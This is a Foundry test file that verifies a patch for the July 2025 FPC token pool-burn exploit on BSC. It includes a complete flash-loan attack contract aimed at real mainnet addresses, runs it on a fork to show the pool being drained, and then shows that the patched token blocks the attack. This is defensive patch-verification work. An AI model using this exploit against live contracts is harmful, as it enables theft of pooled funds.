// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the FPC token (BSC, July 2025) pool-burn exploit.
//
// The fix (patch/fix.diff): the sell branch of FPC's _update() no longer calls
// burnLpToken(), which is removed. A sell still pays its 2% DEAD burn and 3% market
// fee from the seller, but FPC is never moved out of the FPC/USDT pair and the pair
// is never sync()ed mid-transfer. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/future/token.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-07-FPC_exp --match-path test/FPC_patch.sol -vv

interface IFPCPatchERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IFPCPatchPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IFPCPatchRouter {
    function getAmountsOut(uint256 amountIn, address[] memory path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IFPCPatchV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

address constant P_USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant P_V3_POOL = 0x92b7807bF19b7DDdf89b706143896d05228f3121;
address constant P_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant P_PAIR = 0xa1e08E10Eb09857A8C6F2Ef6CCA297c1a081eD6B; // token0 = USDT, token1 = FPC
address constant P_FPC = 0xB192D4A737430AA61CEA4Ce9bFb6432f7D42592F;

/// The DeFiHackLabs attack from test/FPC_exp.sol (testExploit + pancakeV3FlashCallback +
/// pancakeCall), moved into its own contract so it can run against both versions.
contract FPCPatchAttacker {
    function run() external {
        IFPCPatchV3Pool(P_V3_POOL).flash(address(this), 23_020_000 ether, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        uint256 amountIn = 23_019_990 ether;
        address[] memory path = new address[](2);
        path[0] = P_USDT;
        path[1] = P_FPC;
        uint256[] memory amounts = IFPCPatchRouter(P_ROUTER).getAmountsOut(amountIn, path);
        IFPCPatchPair(P_PAIR).swap(1 ether, amounts[1], address(this), hex"00");

        FPCPatchHelper helper = new FPCPatchHelper();
        IFPCPatchERC20(P_FPC).transfer(address(helper), 247_441_170_766_403_071_054_109);
        helper.swap(P_ROUTER, P_FPC);

        IFPCPatchERC20(P_USDT).transfer(P_V3_POOL, 23_020_000 ether + fee0);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        IFPCPatchERC20 usdt = IFPCPatchERC20(P_USDT);
        usdt.transfer(P_PAIR, usdt.balanceOf(address(this)));
    }
}

contract FPCPatchHelper {
    function swap(address routerAddr, address fpcAddr) external {
        IFPCPatchERC20 fpc = IFPCPatchERC20(fpcAddr);
        fpc.approve(routerAddr, type(uint256).max);
        uint256 balance = fpc.balanceOf(address(this));
        address[] memory path = new address[](2);
        path[0] = P_FPC;
        path[1] = P_USDT;
        IFPCPatchRouter(routerAddr).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            balance, 0, path, msg.sender, block.timestamp
        );
    }
}

contract FPCPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb192d4a737430aa61cea4ce9bfb6432f7d42592f.hex";
    IFPCPatchERC20 constant USDT = IFPCPatchERC20(P_USDT);
    IFPCPatchERC20 constant FPC = IFPCPatchERC20(P_FPC);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 52_624_701 - 1);
        vm.label(P_FPC, "FPC");
        vm.label(P_PAIR, "FPC/USDT pair");
    }

    /// Test-only funding for FPCPatchProbe (sets its USDT balance to `amount`).
    function topUp(uint256 amount) external {
        deal(P_USDT, msg.sender, amount);
    }

    function _applyPatch() internal {
        vm.etch(P_FPC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 usdtReserve, uint256 fpcReserve) {
        (uint112 r0, uint112 r1,) = IFPCPatchPair(P_PAIR).getReserves();
        return (r0, r1);
    }

    /// Control: on the original code the same attack drains the pair's USDT.
    function test_vulnerable_exploitDrainsPool() public {
        (uint256 usdtBefore,) = _reserves();
        FPCPatchAttacker attacker = new FPCPatchAttacker{salt: bytes32(uint256(0xf9c))}();
        attacker.run();
        (uint256 usdtAfter, uint256 fpcAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair USDT reserve before", usdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT reserve after", usdtAfter, 18);
        emit log_named_decimal_uint("vulnerable: pair FPC reserve after", fpcAfter, 18);
        assertGt(USDT.balanceOf(address(attacker)), 4_600_000 ether, "vulnerable pair should be drained");
        assertLt(usdtAfter, 1 ether, "pair's USDT side emptied");
    }

    /// The patched token: the same attack cannot repay its flash loan, so it reverts and the
    /// pair keeps its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 usdtBefore, uint256 fpcBefore) = _reserves();
        FPCPatchAttacker attacker = new FPCPatchAttacker{salt: bytes32(uint256(0xf9c))}();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        (uint256 usdtAfter, uint256 fpcAfter) = _reserves();
        emit log_named_decimal_uint("patched: pair USDT reserve after", usdtAfter, 18);
        emit log_named_decimal_uint("patched: pair FPC reserve after", fpcAfter, 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(usdtAfter, usdtBefore, "pair keeps its USDT");
        assertEq(fpcAfter, fpcBefore, "pair keeps its FPC");
    }

    /// Diagnostic for the patched run: the attack's sell no longer moves the pair's FPC out,
    /// so the dump returns far less USDT than the flash loan it must repay.
    function test_patched_sellDoesNotDeletePoolReserve() public {
        _applyPatch();
        FPCPatchProbe probe = new FPCPatchProbe{salt: bytes32(uint256(0xf9c))}();
        probe.run();
        emit log_named_decimal_uint("patched: pair FPC reserve before the sell", probe.fpcReserveBeforeSell(), 18);
        emit log_named_decimal_uint("patched: pair FPC reserve after the sell", probe.fpcReserveAfterSell(), 18);
        emit log_named_decimal_uint("patched: USDT the sell returns", probe.usdtFromSell(), 18);
        emit log_named_decimal_uint("patched: USDT owed to the flash pool", probe.owed(), 18);
        assertGt(probe.fpcReserveAfterSell(), probe.fpcReserveBeforeSell(), "the sell adds FPC to the pool");
        assertLt(probe.usdtFromSell(), probe.owed(), "the dump cannot repay the loan");
    }

    /// The patch keeps normal selling working: an honest holder sells 1,000 FPC through the
    /// router; the sell still pays the 2% DEAD burn and 3% market fee, the pool receives the
    /// other 95%, and the seller is paid in USDT. (The holder is funded with `deal` because
    /// the sparse fork state has no stored `maxBuyRate`, so a router buy would hit a zero cap.)
    function test_patched_honestSellStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        uint256 amount = 1_000 ether;
        deal(P_FPC, user, amount);

        (uint256 usdtBefore, uint256 fpcBefore) = _reserves();
        uint256 deadBefore = FPC.balanceOf(0x000000000000000000000000000000000000dEaD);

        address[] memory sellPath = new address[](2);
        sellPath[0] = P_FPC;
        sellPath[1] = P_USDT;
        vm.startPrank(user);
        FPC.approve(P_ROUTER, type(uint256).max);
        IFPCPatchRouter(P_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, sellPath, user, block.timestamp
        );
        vm.stopPrank();

        (uint256 usdtAfter, uint256 fpcAfter) = _reserves();
        uint256 usdtBack = USDT.balanceOf(user);
        emit log_named_decimal_uint("patched: USDT received for 1,000 FPC", usdtBack, 18);
        emit log_named_decimal_uint("patched: pair FPC reserve change", fpcAfter - fpcBefore, 18);
        assertEq(FPC.balanceOf(user), 0, "user sold everything");
        assertEq(fpcAfter - fpcBefore, amount - (amount * 3) / 100 - (amount * 2) / 100, "pool gets 95%");
        assertEq(FPC.balanceOf(0x000000000000000000000000000000000000dEaD) - deadBefore, (amount * 2) / 100, "2% burned");
        assertGt(usdtBack, 0, "seller is paid");
        assertEq(usdtBefore - usdtAfter, usdtBack, "paid out of the pool");
        assertGe(usdtAfter * fpcAfter, usdtBefore * fpcBefore, "constant product not decreased");
    }
}

/// Runs the attack up to the sell and records the numbers instead of repaying, so the
/// patched behaviour can be measured (the full attack reverts).
contract FPCPatchProbe {
    address immutable funder;
    uint256 public fpcReserveBeforeSell;
    uint256 public fpcReserveAfterSell;
    uint256 public usdtFromSell;
    uint256 public owed;

    constructor() {
        funder = msg.sender;
    }

    function run() external {
        IFPCPatchV3Pool(P_V3_POOL).flash(address(this), 23_020_000 ether, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = P_USDT;
        path[1] = P_FPC;
        uint256[] memory amounts = IFPCPatchRouter(P_ROUTER).getAmountsOut(23_019_990 ether, path);
        IFPCPatchPair(P_PAIR).swap(1 ether, amounts[1], address(this), hex"00");

        (, uint112 r1,) = IFPCPatchPair(P_PAIR).getReserves();
        fpcReserveBeforeSell = r1;
        FPCPatchHelper helper = new FPCPatchHelper();
        IFPCPatchERC20(P_FPC).transfer(address(helper), 247_441_170_766_403_071_054_109);
        uint256 usdtBefore = IFPCPatchERC20(P_USDT).balanceOf(address(this));
        helper.swap(P_ROUTER, P_FPC);
        usdtFromSell = IFPCPatchERC20(P_USDT).balanceOf(address(this)) - usdtBefore;
        (, r1,) = IFPCPatchPair(P_PAIR).getReserves();
        fpcReserveAfterSell = r1;
        owed = 23_020_000 ether + fee0;

        // Test-only: the test tops the probe up to the debt so the loan closes and the
        // numbers above survive (the real attack reverts here).
        uint256 bal = IFPCPatchERC20(P_USDT).balanceOf(address(this));
        if (bal < owed) FPCPatchTest(funder).topUp(owed);
        IFPCPatchERC20(P_USDT).transfer(P_V3_POOL, owed);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        IFPCPatchERC20 usdt = IFPCPatchERC20(P_USDT);
        usdt.transfer(P_PAIR, usdt.balanceOf(address(this)));
    }
}
